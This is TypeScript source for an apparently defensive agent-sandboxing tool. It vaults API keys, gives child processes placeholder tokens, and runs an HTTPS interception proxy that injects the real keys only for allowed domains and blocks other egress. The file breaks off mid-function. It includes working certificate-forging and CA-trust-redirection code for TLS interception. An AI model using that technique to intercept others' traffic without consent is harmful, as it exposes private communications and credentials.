import { spawn } from "node:child_process";
import { createHash, createHmac, createSign, generateKeyPairSync, randomBytes } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import https from "node:https";
import type net from "node:net";
import { homedir, tmpdir } from "node:os";
import { dirname, join } from "node:path";
import tls from "node:tls";
import { recordAgentShieldSaving } from "./circuit-breaker.js";
import {
  DEFAULT_OUTBOUND_ALLOWLIST,
  type NetworkEgressPolicy,
  evaluateNetworkEgress,
  matchesDomain,
} from "./egress-filter.js";
import {
  type PreToolUsePayload,
  buildEgressPolicyFromDeny,
  evaluatePreToolUseHook,
  loadDenyPolicy,
} from "./protect.js";
import { type EncryptedVaultSecret, VaultInjector } from "./vault.js";

export const DEFAULT_VAULT_REL_PATH = join(".agentshield", "vault.enc.json");
export const PROXY_TOKEN_PREFIX = "shld_proxy_";

export interface VaultEntryMetadata {
  name: string;
  placeholder: string;
  allowedDomains: string[];
  createdAt: string;
  updatedAt: string;
}

export interface StoredVaultEntry extends VaultEntryMetadata {
  encrypted: EncryptedVaultSecret;
}

interface EncryptedVaultFile {
  version: number;
  updatedAt: string;
  entries: StoredVaultEntry[];
}

export interface VaultSecretMapping {
  name: string;
  placeholder: string;
  realValue: string;
  allowedDomains: string[];
}

export interface VaultOptions {
  vaultPath?: string;
  masterKey?: string | Buffer;
}

const KEY_DOMAIN_HINTS: Array<{ match: RegExp; domains: string[] }> = [
  { match: /^STRIPE_/i, domains: ["api.stripe.com"] },
  { match: /^OPENAI_/i, domains: ["api.openai.com"] },
  { match: /^(?:ANTHROPIC|CLAUDE)_/i, domains: ["api.anthropic.com"] },
  { match: /^(?:GITHUB|GH)_/i, domains: ["api.github.com", "uploads.github.com"] },
  { match: /^RESEND_/i, domains: ["api.resend.com"] },
  { match: /^SLACK_/i, domains: ["slack.com", "api.slack.com", "hooks.slack.com"] },
  { match: /^(?:CLOUDFLARE|CF)_/i, domains: ["api.cloudflare.com"] },
  { match: /^NPM_/i, domains: ["registry.npmjs.org"] },
  { match: /^SENDGRID_/i, domains: ["api.sendgrid.com"] },
  { match: /^TWILIO_/i, domains: ["api.twilio.com"] },
  { match: /^GEMINI_|^GOOGLE_API/i, domains: ["generativelanguage.googleapis.com"] },
];

export function inferAllowedDomainsForKey(keyName: string): string[] {
  for (const hint of KEY_DOMAIN_HINTS) {
    if (hint.match.test(keyName)) {
      return [...hint.domains];
    }
  }
  return [];
}

export function getDefaultVaultPath(): string {
  return process.env.AGENTSHIELD_VAULT_PATH || join(homedir(), DEFAULT_VAULT_REL_PATH);
}

function loadOrCreateVaultMasterKey(vaultPath: string, explicit?: string | Buffer): Buffer {
  if (explicit) {
    return Buffer.isBuffer(explicit) && explicit.length === 32
      ? explicit
      : createHash("sha256").update(explicit).digest();
  }
  if (process.env.AGENTSHIELD_VAULT_KEY) {
    return createHash("sha256").update(process.env.AGENTSHIELD_VAULT_KEY).digest();
  }

  const keyPath = join(dirname(vaultPath), "keys", "vault.master.key");
  if (existsSync(keyPath)) {
    const raw = readFileSync(keyPath, "utf8").trim();
    if (raw.length >= 64) {
      return Buffer.from(raw, "hex").subarray(0, 32);
    }
  }

  const generated = randomBytes(32);
  const keyDir = dirname(keyPath);
  if (!existsSync(keyDir)) mkdirSync(keyDir, { recursive: true });
  writeFileSync(keyPath, `${generated.toString("hex")}\n`, { encoding: "utf8", mode: 0o600 });
  try {
    chmodSync(keyPath, 0o600);
  } catch {
    // Windows ignores POSIX chmod
  }
  return generated;
}

/**
 * Local AES-256-GCM Encrypted Key Vault handing out `shld_proxy_<id>` decoy placeholders.
 */
export class LocalSecretVault {
  public readonly vaultPath: string;
  private readonly masterKey: Buffer;

  constructor(options: VaultOptions = {}) {
    this.vaultPath = options.vaultPath ?? getDefaultVaultPath();
    this.masterKey = loadOrCreateVaultMasterKey(this.vaultPath, options.masterKey);
  }

  private createInjector(): VaultInjector {
    return new VaultInjector({ masterKey: this.masterKey });
  }

  private readRawFile(): EncryptedVaultFile {
    if (!existsSync(this.vaultPath)) {
      return { version: 1, updatedAt: new Date().toISOString(), entries: [] };
    }
    try {
      const parsed = JSON.parse(
        readFileSync(this.vaultPath, "utf8"),
      ) as Partial<EncryptedVaultFile>;
      return {
        version: typeof parsed.version === "number" ? parsed.version : 1,
        updatedAt:
          typeof parsed.updatedAt === "string" ? parsed.updatedAt : new Date().toISOString(),
        entries: Array.isArray(parsed.entries) ? parsed.entries : [],
      };
    } catch {
      return { version: 1, updatedAt: new Date().toISOString(), entries: [] };
    }
  }

  private writeRawFile(file: EncryptedVaultFile): void {
    const dir = dirname(this.vaultPath);
    if (!existsSync(dir)) mkdirSync(dir, { recursive: true });
    writeFileSync(
      this.vaultPath,
      `${JSON.stringify({ ...file, updatedAt: new Date().toISOString() }, null, 2)}\n`,
      { encoding: "utf8", mode: 0o600 },
    );
    try {
      chmodSync(this.vaultPath, 0o600);
    } catch {
      // Ignore on Windows
    }
  }

  private makePlaceholder(name: string): string {
    const id = createHmac("sha256", this.masterKey)
      .update(`${name}:${randomBytes(8).toString("hex")}`)
      .digest("hex")
      .slice(0, 16);
    return `${PROXY_TOKEN_PREFIX}${id}`;
  }

  public setSecret(name: string, realValue: string, allowedDomains?: string[]): VaultEntryMetadata {
    const cleanName = name.trim();
    if (!cleanName) throw new Error("Secret name cannot be empty.");
    if (!realValue) throw new Error(`Secret value for '${cleanName}' cannot be empty.`);

    const file = this.readRawFile();
    const injector = this.createInjector();
    const now = new Date().toISOString();
    const existing = file.entries.find((e) => e.name === cleanName);

    const resolvedDomains =
      allowedDomains && allowedDomains.length > 0
        ? Array.from(new Set(allowedDomains.map((d) => d.trim().toLowerCase()).filter(Boolean)))
        : existing && existing.allowedDomains.length > 0
          ? existing.allowedDomains
          : inferAllowedDomainsForKey(cleanName);

    const placeholder = existing?.placeholder ?? this.makePlaceholder(cleanName);
    const encrypted = injector.encryptSecret(cleanName, realValue);

    const entry: StoredVaultEntry = {
      name: cleanName,
      placeholder,
      allowedDomains: resolvedDomains,
      createdAt: existing?.createdAt ?? now,
      updatedAt: now,
      encrypted,
    };

    const nextEntries = file.entries.filter((e) => e.name !== cleanName);
    nextEntries.push(entry);
    this.writeRawFile({ version: 1, updatedAt: now, entries: nextEntries });

    return {
      name: entry.name,
      placeholder: entry.placeholder,
      allowedDomains: entry.allowedDomains,
      createdAt: entry.createdAt,
      updatedAt: entry.updatedAt,
    };
  }

  public importEnvFile(envPath: string, defaultDomains?: string[]): VaultEntryMetadata[] {
    const content = readFileSync(envPath, "utf8");
    const imported: VaultEntryMetadata[] = [];
    for (const rawLine of content.split(/\r?\n/)) {
      const line = rawLine.trim();
      if (!line || line.startsWith("#")) continue;
      const clean = line.startsWith("export ") ? line.slice(7).trim() : line;
      const eqIdx = clean.indexOf("=");
      if (eqIdx <= 0) continue;
      const name = clean.slice(0, eqIdx).trim();
      let val = clean.slice(eqIdx + 1).trim();
      if (
        (val.startsWith('"') && val.endsWith('"')) ||
        (val.startsWith("'") && val.endsWith("'"))
      ) {
        val = val.slice(1, -1);
      }
      if (!name || !val || val.startsWith(PROXY_TOKEN_PREFIX)) continue;
      imported.push(this.setSecret(name, val, defaultDomains));
    }
    return imported;
  }

  public removeSecret(name: string): boolean {
    const file = this.readRawFile();
    const filtered = file.entries.filter((e) => e.name !== name.trim());
    if (filtered.length === file.entries.length) return false;
    this.writeRawFile({ version: 1, updatedAt: new Date().toISOString(), entries: filtered });
    return true;
  }

  public listSecrets(): VaultEntryMetadata[] {
    return this.readRawFile().entries.map((e) => ({
      name: e.name,
      placeholder: e.placeholder,
      allowedDomains: e.allowedDomains,
      createdAt: e.createdAt,
      updatedAt: e.updatedAt,
    }));
  }

  /**
   * Decrypts stored vault secrets strictly for in-memory proxy token injection.
   */
  public loadActiveMappings(): VaultSecretMapping[] {
    const file = this.readRawFile();
    const injector = this.createInjector();
    const out: VaultSecretMapping[] = [];
    for (const entry of file.entries) {
      const realValue = injector.decryptSecret(entry.encrypted);
      if (realValue !== null) {
        out.push({
          name: entry.name,
          placeholder: entry.placeholder,
          realValue,
          allowedDomains: entry.allowedDomains,
        });
      }
    }
    return out;
  }
}

// --- Pure-Node ASN.1 DER X.509 v3 Certificate Authority for HTTPS MITM Proxy ---

function derLength(len: number): Buffer {
  if (len < 0x80) return Buffer.from([len]);
  const bytes: number[] = [];
  let n = len;
  while (n > 0) {
    bytes.unshift(n & 0xff);
    n >>= 8;
  }
  return Buffer.from([0x80 | bytes.length, ...bytes]);
}

function derTag(tag: number, content: Buffer): Buffer {
  return Buffer.concat([Buffer.from([tag]), derLength(content.length), content]);
}

function derSeq(...items: Buffer[]): Buffer {
  return derTag(0x30, Buffer.concat(items));
}

function derSet(...items: Buffer[]): Buffer {
  return derTag(0x31, Buffer.concat(items));
}

function derInt(value: number | Buffer): Buffer {
  let buf = typeof value === "number" ? Buffer.from([value]) : Buffer.from(value);
  if (typeof value === "number") {
    const bytes: number[] = [];
    let n = value;
    do {
      bytes.unshift(n & 0xff);
      n >>>= 8;
    } while (n > 0);
    buf = Buffer.from(bytes);
  }
  while (buf.length > 1 && buf[0] === 0 && (buf[1] & 0x80) === 0) {
    buf = buf.subarray(1);
  }
  if (buf[0] & 0x80) {
    buf = Buffer.concat([Buffer.from([0x00]), buf]);
  }
  return derTag(0x02, buf);
}

function derBitString(content: Buffer): Buffer {
  return derTag(0x03, Buffer.concat([Buffer.from([0x00]), content]));
}

function derOctetString(content: Buffer): Buffer {
  return derTag(0x04, content);
}

function derOid(oid: string): Buffer {
  const parts = oid.split(".").map((s) => Number.parseInt(s, 10));
  const out: number[] = [parts[0] * 40 + parts[1]];
  for (let i = 2; i < parts.length; i++) {
    let val = parts[i];
    const encoded: number[] = [val & 0x7f];
    val >>>= 7;
    while (val > 0) {
      encoded.unshift((val & 0x7f) | 0x80);
      val >>>= 7;
    }
    out.push(...encoded);
  }
  return derTag(0x06, Buffer.from(out));
}

function derUtf8(str: string): Buffer {
  return derTag(0x0c, Buffer.from(str, "utf8"));
}

function derUtcTime(date: Date): Buffer {
  const yy = String(date.getUTCFullYear() % 100).padStart(2, "0");
  const mm = String(date.getUTCMonth() + 1).padStart(2, "0");
  const dd = String(date.getUTCDate()).padStart(2, "0");
  const hh = String(date.getUTCHours()).padStart(2, "0");
  const mi = String(date.getUTCMinutes()).padStart(2, "0");
  const ss = String(date.getUTCSeconds()).padStart(2, "0");
  return derTag(0x17, Buffer.from(`${yy}${mm}${dd}${hh}${mi}${ss}Z`, "ascii"));
}

function derCnName(commonName: string): Buffer {
  return derSeq(derSet(derSeq(derOid("2.5.4.3"), derUtf8(commonName))));
}

function derToPem(label: string, der: Buffer): string {
  const b64 = der.toString("base64");
  const lines = b64.match(/.{1,64}/g) ?? [b64];
  return `-----BEGIN ${label}-----\n${lines.join("\n")}\n-----END ${label}-----\n`;
}

function parseIpv4Bytes(host: string): Buffer | null {
  const m = host.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/);
  if (!m) return null;
  const nums = [Number(m[1]), Number(m[2]), Number(m[3]), Number(m[4])];
  if (nums.some((n) => n < 0 || n > 255)) return null;
  return Buffer.from(nums);
}

function signX509Certificate(opts: {
  subjectCn: string;
  issuerCn: string;
  subjectSpkiDer: Buffer;
  issuerPrivateKeyPem: string;
  isCa: boolean;
  sanHost?: string;
  daysValid?: number;
}): string {
  const serial = randomBytes(16);
  serial[0] = (serial[0] & 0x7f) | 0x01;

  const sha256RsaAlg = derSeq(derOid("1.2.840.113549.1.1.11"), Buffer.from([0x05, 0x00]));
  const now = Date.now();
  const validity = derSeq(
    derUtcTime(new Date(now - 3600_000)),
    derUtcTime(new Date(now + (opts.daysValid ?? 30) * 86_400_000)),
  );

  const extensions: Buffer[] = [];
  // BasicConstraints (2.5.29.19), critical
  const bcVal = opts.isCa ? derSeq(Buffer.from([0x01, 0x01, 0xff])) : derSeq();
  extensions.push(
    derSeq(derOid("2.5.29.19"), Buffer.from([0x01, 0x01, 0xff]), derOctetString(bcVal)),
  );

  // KeyUsage (2.5.29.15), critical
  const kuBits = opts.isCa ? Buffer.from([0x01, 0x06]) : Buffer.from([0x05, 0xa0]);
  extensions.push(
    derSeq(
      derOid("2.5.29.15"),
      Buffer.from([0x01, 0x01, 0xff]),
      derOctetString(derTag(0x03, kuBits)),
    ),
  );

  if (opts.sanHost) {
    const cleanHost = opts.sanHost.replace(/^\[|\]$/g, "");
    const ipv4 = parseIpv4Bytes(cleanHost);
    const altNames: Buffer[] = ipv4
      ? [derTag(0x87, ipv4)]
      : [derTag(0x82, Buffer.from(cleanHost, "ascii"))];
    extensions.push(derSeq(derOid("2.5.29.17"), derOctetString(derSeq(...altNames))));
  }

  const tbs = derSeq(
    derTag(0xa0, derInt(2)), // v3
    derInt(serial),
    sha256RsaAlg,
    derCnName(opts.issuerCn),
    validity,
    derCnName(opts.subjectCn),
    opts.subjectSpkiDer,
    derTag(0xa3, derSeq(...extensions)),
  );

  const signer = createSign("sha256");
  signer.update(tbs);
  const sig = signer.sign(opts.issuerPrivateKeyPem);

  const certDer = derSeq(tbs, sha256RsaAlg, derBitString(sig));
  return derToPem("CERTIFICATE", certDer);
}

export interface EphemeralProxyCa {
  caCertPem: string;
  caPrivateKeyPem: string;
  issuerCn: string;
  issueHostCert(host: string): { keyPem: string; certPem: string };
}

export function createEphemeralProxyCa(): EphemeralProxyCa {
  const issuerCn = "AgentShield Ephemeral Outbound Proxy CA";
  const caKeys = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const caPrivateKeyPem = caKeys.privateKey.export({ type: "pkcs8", format: "pem" }).toString();
  const caSpkiDer = caKeys.publicKey.export({ type: "spki", format: "der" }) as Buffer;
  const caCertPem = signX509Certificate({
    subjectCn: issuerCn,
    issuerCn,
    subjectSpkiDer: caSpkiDer,
    issuerPrivateKeyPem: caPrivateKeyPem,
    isCa: true,
    daysValid: 30,
  });

  // Shared leaf RSA keypair (fast per-host cert issuance) + per-host cert cache
  const leafKeys = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const leafKeyPem = leafKeys.privateKey.export({ type: "pkcs8", format: "pem" }).toString();
  const leafSpkiDer = leafKeys.publicKey.export({ type: "spki", format: "der" }) as Buffer;
  const certCache = new Map<string, string>();

  return {
    caCertPem,
    caPrivateKeyPem,
    issuerCn,
    issueHostCert(host: string) {
      const normalized = host.toLowerCase();
      let certPem = certCache.get(normalized);
      if (!certPem) {
        certPem = signX509Certificate({
          subjectCn: normalized,
          issuerCn,
          subjectSpkiDer: leafSpkiDer,
          issuerPrivateKeyPem: caPrivateKeyPem,
          isCa: false,
          sanHost: normalized,
          daysValid: 7,
        });
        certCache.set(normalized, certPem);
      }
      return { keyPem: leafKeyPem, certPem };
    },
  };
}

// --- Outbound Fake-Token HTTP + HTTPS MITM Proxy ---

export interface FakeTokenProxyStats {
  requestsAllowed: number;
  requestsBlocked: number;
  tokensInjected: number;
  responsesScrubbed: number;
}

export interface UpstreamResolutionTarget {
  host: string;
  port: number;
  protocol?: "http" | "https";
  rejectUnauthorized?: boolean;
}

export interface FakeTokenOutboundProxyOptions {
  secretMappings: VaultSecretMapping[];
  allowedDomains?: string[];
  blockedDomains?: string[];
  allowLoopbackTargets?: boolean;
  listenHost?: string;
  listenPort?: number;
  ca?: EphemeralProxyCa;
  upstreamResolver?: (host: string, port: number) => UpstreamResolutionTarget | null;
  onEvent?: (event: {
    action: "allowed" | "blocked" | "injected";
    host: string;
    reason?: string;
    tokenName?: string;
  }) => void;
}

export class FakeTokenOutboundProxy {
  private readonly mappings: VaultSecretMapping[];
  private readonly allowedDomains: string[];
  private readonly blockedDomains: string[];
  private readonly allowLoopbackTargets: boolean;
  private readonly listenHost: string;
  private readonly listenPort: number;
  private readonly upstreamResolver?: FakeTokenOutboundProxyOptions["upstreamResolver"];
  private readonly onEvent?: FakeTokenOutboundProxyOptions["onEvent"];
  public readonly ca: EphemeralProxyCa;
  private proxyServer: http.Server | null = null;
  private mitmServer: http.Server | null = null;
  private boundPort = 0;
  private readonly activeSockets = new Set<net.Socket>();
  public readonly stats: FakeTokenProxyStats = {
    requestsAllowed: 0,
    requestsBlocked: 0,
    tokensInjected: 0,
    responsesScrubbed: 0,
  };

  constructor(options: FakeTokenOutboundProxyOptions) {
    this.mappings = options.secretMappings;
    const secretDomains = options.secretMappings.flatMap((m) => m.allowedDomains);
    const mergedAllow = new Set<string>(
      options.allowedDomains && options.allowedDomains.length > 0
        ? options.allowedDomains
        : [...DEFAULT_OUTBOUND_ALLOWLIST, ...secretDomains],
    );
    for (const d of secretDomains) {
      mergedAllow.add(d);
    }
    this.allowedDomains = Array.from(mergedAllow);
    this.blockedDomains = options.blockedDomains ?? [];
    this.allowLoopbackTargets = Boolean(options.allowLoopbackTargets);
    this.listenHost = options.listenHost ?? "127.0.0.1";
    this.listenPort = options.listenPort ?? 0;
    this.upstreamResolver = options.upstreamResolver;
    this.onEvent = options.onEvent;
    this.ca = options.ca ?? createEphemeralProxyCa();
  }

  public getPort(): number {
    return this.boundPort;
  }

  public getProxyUrl(): string {
    return `http://${this.listenHost}:${this.boundPort}`;
  }

  public evaluateHost(targetHostOrUrl: string): {
    isBlocked: boolean;
    reason?: string;
    host: string;
  } {
    const egressPolicy: NetworkEgressPolicy = {
      denyMetadata: true,
      denyLoopback: !this.allowLoopbackTargets,
      allowedDomains: this.allowedDomains,
      blockedDomains: this.blockedDomains,
    };
    const verdict = evaluateNetworkEgress(targetHostOrUrl, egressPolicy);
    return {
      isBlocked: verdict.isBlocked,
      reason: verdict.reason,
      host: verdict.normalizedHost ?? targetHostOrUrl,
    };
  }

  private injectTokensForHost(
    text: string,
    targetHost: string,
  ): { text: string; injected: number; blockedReason?: string } {
    let updated = text;
    let injected = 0;

    for (const mapping of this.mappings) {
      if (!updated.includes(mapping.placeholder)) continue;

      const hostAllowedForSecret =
        mapping.allowedDomains.length === 0 ||
        mapping.allowedDomains.some((pattern) => matchesDomain(targetHost, pattern));
      if (!hostAllowedForSecret) {
        return {
          text,
          injected: 0,
          blockedReason: `Blocked by AgentShield: Fake token '${mapping.name}' (${mapping.placeholder}) cannot be sent to '${targetHost}'. Allowed domains: [${mapping.allowedDomains.join(", ")}].`,
        };
      }

      updated = updated.replaceAll(mapping.placeholder, mapping.realValue);
      injected++;
      this.stats.tokensInjected++;
      this.onEvent?.({ action: "injected", host: targetHost, tokenName: mapping.name });
    }

    return { text: updated, injected };
  }

  private scrubSecretsInResponse(text: string): { text: string; scrubbed: number } {
    let updated = text;
    let scrubbed = 0;
    for (const mapping of this.mappings) {
      if (mapping.realValue && updated.includes(mapping.realValue)) {
        updated = updated.replaceAll(mapping.realValue, mapping.placeholder);
        scrubbed++;
        this.stats.responsesScrubbed++;
        recordAgentShieldSaving({
          category: "secret_redacted",
          summary: `Scrubbed '${mapping.name}' echo from outbound HTTP response`,
        });
      }
    }
    return { text: updated, scrubbed };
  }

  private async handleProxiedHttpRequest(
    req: http.IncomingMessage,
    res: http.ServerResponse,
    scheme: "http" | "https",
    overrideHost?: string,
    overridePort?: number,
  ): Promise<void> {
    let targetHost = overrideHost || "";
    let targetPort = overridePort ?? (scheme === "https" ? 443 : 80);
    let targetPath = req.url || "/";
    let targetScheme = scheme;

    if (!overrideHost && req.url && /^https?:\/\//i.test(req.url)) {
      const parsed = new URL(req.url);
      targetScheme = parsed.protocol === "https:" ? "https" : "http";
      targetHost = parsed.hostname;
      targetPort = parsed.port
        ? Number.parseInt(parsed.port, 10)
        : targetScheme === "https"
          ? 443
          : 80;
      targetPath = `${parsed.pathname}${parsed.search}`;
    } else if (!targetHost && req.headers.host) {
      const parsed = new URL(`${scheme}://${req.headers.host}`);
      targetHost = parsed.hostname;
      targetPort = parsed.port ? Number.parseInt(parsed.port, 10) : targetPort;
    }

    const hostCheck = this.evaluateHost(`${targetScheme}://${targetHost}:${targetPort}`);
    if (hostCheck.isBlocked) {
      this.stats.requestsBlocked++;
      this.onEvent?.({ action: "blocked", host: hostCheck.host, reason: hostCheck.reason });
      recordAgentShieldSaving({
        category: "outbound_exfil_blocked",
        summary: hostCheck.reason || `Blocked outbound proxy request to '${hostCheck.host}'`,
      });
      res.writeHead(403, { "content-type": "application/json" });
      res.end(
        JSON.stringify({
          error: "Blocked by AgentShield Outbound Firewall",
          host: hostCheck.host,
          reason: hostCheck.reason,
        }),
      );
      return;
    }

    const bodyChunks: Buffer[] = [];
    for await (const chunk of req) {
      bodyChunks.push(typeof chunk === "string" ? Buffer.from(chunk) : chunk);
    }
    const rawBody = Buffer.concat(bodyChunks).toString("utf8");

    // Inject real secrets into path, headers, and UTF-8 body ONLY if host is authorized per token
    const pathInj = this.injectTokensForHost(targetPath, hostCheck.host);
    if (pathInj.blockedReason) {
      this.stats.requestsBlocked++;
      this.onEvent?.({ action: "blocked", host: hostCheck.host, reason: pathInj.blockedReason });
      res.writeHead(403, { "content-type": "application/json" });
      res.end(JSON.stringify({ error: pathInj.blockedReason }));
      return;
    }

    const bodyInj = this.injectTokensForHost(rawBody, hostCheck.host);
    if (bodyInj.blockedReason) {
      this.stats.requestsBlocked++;
      this.onEvent?.({ action: "blocked", host: hostCheck.host, reason: bodyInj.blockedReason });
      res.writeHead(403, { "content-type": "application/json" });
      res.end(JSON.stringify({ error: bodyInj.blockedReason }));
      return;
    }

    const outHeaders: Record<string, string | string[]> = {};
    for (const [k, v] of Object.entries(req.headers)) {
      if (v === undefined) continue;
      const lowerKey = k.toLowerCase();
      if (
        lowerKey === "proxy-connection" ||
        lowerKey === "proxy-authorization" ||
        lowerKey === "transfer-encoding" ||
        lowerKey === "content-length"
      ) {
        continue;
      }
      if (Array.isArray(v)) {
        const nextArr: string[] = [];
        for (const item of v) {
          const hdrInj = this.injectTokensForHost(item, hostCheck.host);
          if (hdrInj.blockedReason) {
            this.stats.requestsBlocked++;
            res.writeHead(403, { "content-type": "application/json" });
            res.end(JSON.stringify({ error: hdrInj.blockedReason }));
            return;
          }
          nextArr.push(hdrInj.text);
        }
        outHeaders[k] = nextArr;
      } else {
        const hdrInj = this.injectTokensForHost(v, hostCheck.host);
        if (hdrInj.blockedReason) {
          this.stats.requestsBlocked++;
          res.writeHead(403, { "content-type": "application/json" });
          res.end(JSON.stringify({ error: hdrInj.blockedReason }));
          return;
        }
        outHeaders[k] = hdrInj.text;
      }
    }

    const bodyBuf = Buffer.from(bodyInj.text, "utf8");
    if (bodyBuf.length > 0 || outHeaders["content-length"] !== undefined) {
      outHeaders["content-length"] = String(bodyBuf.length);
    }

    const resolved = this.upstreamResolver?.(hostCheck.host, targetPort);
    const connectHost = resolved?.host ?? hostCheck.host;
    const connectPort = resolved?.port ?? targetPort;
    const connectProto = resolved?.protocol ?? targetScheme;
    const rejectUnauthorized = resolved?.rejectUnauthorized ?? true;

    this.stats.requestsAllowed++;
    this.onEvent?.({ action: "allowed", host: hostCheck.host });

    await new Promise<void>((resolve) => {
      const transport = connectProto === "https" ? https : http;
      const upstreamReq = transport.request(
        {
          host: connectHost,
          port: connectPort,
          path: pathInj.text,
          method: req.method || "GET",
          headers: outHeaders,
          ...(connectProto === "https" ? { rejectUnauthorized, servername: hostCheck.host } : {}),
        },
        (upstreamRes) => {
          const resChunks: Buffer[] = [];
          upstreamRes.on("data", (d) => resChunks.push(typeof d === "string" ? Buffer.from(d) : d));
          upstreamRes.on("end", () => {
            const rawResp = Buffer.concat(resChunks);
            const respStr = rawResp.toString("utf8");
            const scrubbedResp = this.scrubSecretsInResponse(respStr);
            const outBody =
              scrubbedResp.scrubbed > 0 ? Buffer.from(scrubbedResp.text, "utf8") : rawResp;

            const respHeaders: Record<string, string | string[]> = {};
            for (const [rk, rv] of Object.entries(upstreamRes.headers)) {
              if (rv === undefined || rk.toLowerCase() === "transfer-encoding") continue;
              respHeaders[rk] = Array.isArray(rv)
                ? rv.map((val) => this.scrubSecretsInResponse(val).text)
                : this.scrubSecretsInResponse(rv).text;
            }
            respHeaders["content-length"] = String(outBody.length);
            res.writeHead(upstreamRes.statusCode ?? 200, respHeaders);
            res.end(outBody);
            resolve();
          });
        },
      );

      upstreamReq.on("error", (err) => {
        if (!res.headersSent) {
          res.writeHead(502, { "content-type": "application/json" });
          res.end(JSON.stringify({ error: `Upstream proxy error: ${err.message}` }));
        }
        resolve();
      });

      if (bodyBuf.length > 0) {
        upstreamReq.write(bodyBuf);
      }
      upstreamReq.end();
    });
  }

  public async start(): Promise<void> {
    this.mitmServer = http.createServer((req, res) => {
      const sock = req.socket as tls.TLSSocket & {
        _agentshieldTarget?: { host: string; port: number };
      };
      const target = sock._agentshieldTarget;
      void this.handleProxiedHttpRequest(req, res, "https", target?.host, target?.port);
    });
    this.mitmServer.on("clientError", (_err, sock) => {
      sock.destroy();
    });

    this.proxyServer = http.createServer((req, res) => {
      void this.handleProxiedHttpRequest(req, res, "http");
    });

    this.proxyServer.on("connection", (sock) => {
      this.activeSockets.add(sock);
      sock.unref?.();
      sock.on("close", () => this.activeSockets.delete(sock));
    });

    this.proxyServer.on("connect", (req, clientSocket: net.Socket, head: Buffer) => {
      this.activeSockets.add(clientSocket);
      clientSocket.on("close", () => this.activeSockets.delete(clientSocket));

      const authority = req.url || "";
      const colonIdx = authority.lastIndexOf(":");
      const targetHost =
        colonIdx > 0 ? authority.slice(0, colonIdx).replace(/^\[|\]$/g, "") : authority;
      const targetPort =
        colonIdx > 0 ? Number.parseInt(authority.slice(colonIdx + 1), 10) || 443 : 443;

      const hostCheck = this.evaluateHost(`https://${targetHost}:${targetPort}`);
      if (hostCheck.isBlocked) {
        this.stats.requestsBlocked++;
        this.onEvent?.({ action: "blocked", host: hostCheck.host, reason: hostCheck.reason });
        recordAgentShieldSaving({
          category: "outbound_exfil_blocked",
          summary: hostCheck.reason || `Blocked HTTPS CONNECT tunnel to '${hostCheck.host}'`,
        });
        clientSocket.write(
          `HTTP/1.1 403 Forbidden\r\nContent-Type: text/plain\r\nX-AgentShield-Reason: ${hostCheck.reason || "Blocked by AgentShield Outbound Firewall"}\r\nConnection: close\r\n\r\n${hostCheck.reason || "Blocked by AgentShield Outbound Firewall"}\n`,
        );
        clientSocket.destroy();
        return;
      }

      const leaf = this.ca.issueHostCert(hostCheck.host);
      clientSocket.write("HTTP/1.1 200 Connection Established\r\n\r\n");
      if (head && head.length > 0) {
        clientSocket.unshift(head);
      }

      const tlsSock = new tls.TLSSocket(clientSocket, {
        isServer: true,
        key: leaf.keyPem,
        cert: leaf.certPem,
      }) as tls.TLSSocket & { _agentshieldTarget?: { host: string; port: number } };
      tlsSock._agentshieldTarget = { host: hostCheck.host, port: targetPort };
      tlsSock.on("error", () => tlsSock.destroy());

      this.mitmServer?.emit("connection", tlsSock);
    });

    await new Promise<void>((resolve, reject) => {
      this.proxyServer?.once("error", reject);
      this.proxyServer?.listen(this.listenPort, this.listenHost, () => {
        const addr = this.proxyServer?.address();
        if (addr && typeof addr === "object") {
          this.boundPort = addr.port;
        }
        resolve();
      });
    });
    this.proxyServer.unref?.();
  }

  public async stop(): Promise<void> {
    for (const sock of this.activeSockets) {
      sock.destroy();
    }
    this.activeSockets.clear();
    if (this.mitmServer) {
      this.mitmServer.closeAllConnections?.();
      await new Promise<void>((res) => this.mitmServer?.close(() => res()));
      this.mitmServer = null;
    }
    if (this.proxyServer) {
      this.proxyServer.closeAllConnections?.();
      await new Promise<void>((res) => this.proxyServer?.close(() => res()));
      this.proxyServer = null;
    }
  }
}

// --- proxy-run Child Command Runner ---

export interface ProxyRunOptions {
  command: string[];
  cwd?: string;
  env?: NodeJS.ProcessEnv;
  vaultPath?: string;
  masterKey?: string | Buffer;
  allowedDomains?: string[];
  blockedDomains?: string[];
  allowLoopbackTargets?: boolean;
  dryRun?: boolean;
  silent?: boolean;
  upstreamResolver?: FakeTokenOutboundProxyOptions["upstreamResolver"];
}

export interface ProxyRunResult {
  exitCode: number;
  blocked: boolean;
  blockReason?: string;
  proxyPort: number;
  injectedTokenNames: string[];
  stats: FakeTokenProxyStats;
}

export function buildSanitizedChildEnv(
  baseEnv: NodeJS.ProcessEnv,
  mappings: VaultSecretMapping[],
  proxyUrl: string,
  caCertPath: string,
  allowedDomains: string[],
): NodeJS.ProcessEnv {
  const realValues = new Set(mappings.map((m) => m.realValue).filter(Boolean));
  const nextEnv: NodeJS.ProcessEnv = {};

  for (const [k, v] of Object.entries(baseEnv)) {
    if (v === undefined) continue;
    // Strip plaintext copies of any vaulted secret from inherited parent environment
    if (realValues.has(v)) {
      const matching = mappings.find((m) => m.realValue === v);
      nextEnv[k] = matching ? matching.placeholder : "[AGENTSHIELD_VAULTED]";
    } else {
      nextEnv[k] = v;
    }
  }

  // Expose fake placeholder tokens to the AI / child process instead of real keys
  for (const m of mappings) {
    nextEnv[m.name] = m.placeholder;
  }

  nextEnv.HTTP_PROXY = proxyUrl;
  nextEnv.HTTPS_PROXY = proxyUrl;
  nextEnv.http_proxy = proxyUrl;
  nextEnv.https_proxy = proxyUrl;
  nextEnv.ALL_PROXY = proxyUrl;
  nextEnv.NODE_EXTRA_CA_CERTS = caCertPath;
  nextEnv.SSL_CERT_FILE = caCertPath;
  nextEnv.REQUESTS_CA_BUNDLE = caCertPath;
  nextEnv.CURL_CA_BUNDLE = caCertPath;
  nextEnv.AGENTSHIELD_PROXY_ACTIVE = "1";
  nextEnv.AGENTSHIELD_ALLOWED_DOMAINS = allowedDomains.join(",");

  return nextEnv;
}

export async function runWithFakeTokenProxy(options: ProxyRunOptions): Promise<ProxyRunResult> {
  if (!options.command || options.command.length === 0) {
    throw new Error("Missing command. Usage: agentshield proxy-run -- <command>");
  }

